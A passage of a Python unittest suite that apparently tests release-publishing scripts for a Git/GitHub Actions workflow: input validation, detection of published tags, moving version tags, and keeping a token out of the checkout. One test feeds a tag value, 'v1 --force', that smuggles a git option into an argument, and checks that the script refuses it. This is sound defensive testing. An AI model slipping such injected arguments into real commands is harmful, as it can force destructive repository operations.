        result = self.publish(release, outputs, bundle)
        self.assertNotEqual(result.returncode, 0)
        self.assertEqual(result.stderr.split("Nothing was pushed:\n", 1)[1].split(), ["lib"])
        self.assert_nothing_published(source)

    def test_invalid_inputs_are_refused(self):
        release = self.clone("release")
        source = self.git("rev-parse", "HEAD")
        outputs, bundle = self.prepare()
        for message, env in (
            ("must be full lowercase commit SHAs", {"RELEASE_COMMIT_SHA": outputs["commit-sha"][:7]}),
            ("must be full lowercase commit SHAs", {"RELEASE_COMMIT_SHA": outputs["commit-sha"].upper()}),
            ("must be full lowercase commit SHAs", {"RELEASE_SOURCE_SHA": "main"}),
            ("The release tag is not a valid tag name", {"RELEASE_TAG": ""}),
            ("The release tag is not a valid tag name", {"RELEASE_TAG": "v1 --force"}),
            ("The target branch is not a valid branch name", {"RELEASE_TARGET_BRANCH": ""}),
            ("The target branch is not a valid branch name", {"RELEASE_TARGET_BRANCH": "main..x"}),
        ):
            with self.subTest(env=env):
                result = self.publish(release, outputs, bundle, **env)
                self.assertNotEqual(result.returncode, 0)
                self.assertIn(message, result.stderr)
                self.assert_nothing_published(source)


class GitStateTests(ReleaseRepositoryTestCase):
    def state(self, tag, commit_sha="", prefix="v", repo=None, **env):
        result, outputs = self.script(STATE_SCRIPT, repo or self.work, **{
            "RELEASE_TAG": tag, "RELEASE_COMMIT_SHA": commit_sha, "RELEASE_VERSION": tag.removeprefix(prefix), **env,
        })
        self.assertEqual(result.returncode, 0, result.stderr)
        return outputs

    def release(self, *tags, annotated=False):
        for tag in tags:
            options = ["-a", "-m", "Release"] if annotated else []
            run(["git", "-c", "user.name=Release Test", "-c", "user.email=test@example.invalid", "tag", *options, tag], self.work)
            run(["git", "push", "--quiet", "origin", f"refs/tags/{tag}"], self.work)

    def test_action_always_runs_the_check(self):
        block = step(ROOT / "release/git-state/action.yml", "Check published release", 4)
        for line in (
            "      id: state\n",
            "      if: always()\n",
            "        RELEASE_TAG: ${{ inputs.tag }}\n",
            "        RELEASE_COMMIT_SHA: ${{ inputs.commit-sha }}\n",
            "        RELEASE_VERSION: ${{ inputs.version }}\n",
            "        RELEASE_TOKEN: ${{ inputs.token }}\n",
            '      run: bash "${RELEASE_ACTION_PATH}/state.sh"',
        ):
            self.assertIn(line, block)

    def test_release_is_published_only_when_the_remote_tag_is_at_the_expected_commit(self):
        head = self.git("rev-parse", "HEAD")
        self.assertEqual(self.state("v1.2.3", head)["published"], "false")
        self.release("v1.2.3")
        self.assertEqual(self.state("v1.2.3", head)["published"], "true")
        self.assertEqual(self.state("v1.2.3", "0" * 40)["published"], "false")
        # Without a commit, no release was created in this run, whatever tags exist.
        self.assertEqual(self.state("v1.2.3")["published"], "false")

    def test_annotated_tag_is_compared_by_its_commit(self):
        self.release("v1.2.3", annotated=True)
        self.assertEqual(self.state("v1.2.3", self.git("rev-parse", "HEAD"))["published"], "true")

    def test_local_tag_that_was_never_pushed_is_not_published(self):
        run(["git", "tag", "v1.2.3"], self.work)
        self.assertEqual(self.state("v1.2.3", self.git("rev-parse", "HEAD"))["published"], "false")

    def test_release_that_was_not_created_is_not_published(self):
        self.release("v1.2.3")
        self.assertEqual(self.state("", self.git("rev-parse", "HEAD"))["published"], "false")
        # No remote is read for a release that was not created, so a remote that cannot be read does not matter.
        self.assertEqual(self.state("v1.2.3", RELEASE_REMOTE=str(self.root / "missing.git"))["published"], "false")

    def test_remote_that_cannot_be_read_fails_instead_of_skipping_the_promotion(self):
        self.release("v1.2.3")
        result, outputs = self.script(STATE_SCRIPT, self.work, **{
            "RELEASE_TAG": "v1.2.3", "RELEASE_COMMIT_SHA": self.git("rev-parse", "HEAD"), "RELEASE_VERSION": "1.2.3",
            "RELEASE_REMOTE": str(self.root / "missing.git"), "RELEASE_STATE_ATTEMPTS": "2", "RELEASE_STATE_RETRY_SECONDS": "0",
        })
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("it is unknown whether v1.2.3 was published", result.stderr)
        self.assertEqual(outputs["published"], "false")

    def test_token_is_not_left_in_the_checkout(self):
        self.release("v1.2.3")
        outputs = self.state("v1.2.3", self.git("rev-parse", "HEAD"), RELEASE_TOKEN="synthetic-token-value")
        self.assertEqual(outputs["published"], "true")
        self.assertNotIn("synthetic-token-value", (self.work / ".git/config").read_text())

    def test_moving_tags_follow_the_newest_release_of_each_series(self):
        head = self.git("rev-parse", "HEAD")
        cases = (
            # released tags, tag checked, expected latest/major/minor
            (("v2026.12.3",), "v2026.12.3", ("true", "true", "true")),
            (("v2026.12.3", "v2026.12.4"), "v2026.12.3", ("false", "false", "false")),
            (("v2026.11.9", "v2026.12.0"), "v2026.11.9", ("false", "false", "true")),
            (("v2026.12.3", "v2027.1.0"), "v2026.12.3", ("false", "true", "true")),
            (("v1.4.0", "v1.4.1", "v1.10.0", "v2.0.0"), "v1.4.1", ("false", "false", "true")),
            (("v1.4.9", "v1.4.10"), "v1.4.9", ("false", "false", "false")),
            (("v1.4.10", "v1.4.9"), "v1.4.10", ("true", "true", "true")),
            # Release candidates, other prefixes and tags that are not versions are not releases.
            (("v1.4.0", "v1.4.1-rc1", "v9.9.9-build", "release-9.9.9", "nightly", "v10"), "v1.4.0", ("true", "true", "true")),
            (("release-1.4.0", "release-1.5.0", "v9.9.9"), "release-1.4.0", ("false", "false", "true")),
        )
        for index, (tags, tag, expected) in enumerate(cases):
            with self.subTest(tags=tags, tag=tag):
                for existing in self.remote("tag", "--list").split():
                    self.remote("tag", "--delete", existing)
                    run(["git", "tag", "--delete", existing], self.work)
                self.release(*tags, annotated=index % 2 == 1)
                prefix = "release-" if tag.startswith("release-") else "v"
                outputs = self.state(tag, head, prefix=prefix)
                self.assertEqual(outputs["published"], "true")
                self.assertEqual((outputs["tag-latest"], outputs["tag-major"], outputs["tag-minor"]), expected)

    def test_version_that_cannot_be_compared_keeps_the_moving_tags(self):
        self.release("vnext", "v1.2.3", "v9.9.9")
        head = self.git("rev-parse", "HEAD")
        for tag, version in (("vnext", "next"), ("v1.2.3", ""), ("v1.2.3", "2.0.0")):
            with self.subTest(tag=tag, version=version):
                outputs = self.state(tag, head, RELEASE_VERSION=version)
                self.assertEqual((outputs["published"], outputs["tag-latest"], outputs["tag-major"], outputs["tag-minor"]), ("true", "true", "true", "true"))


if __name__ == "__main__":
    unittest.main()
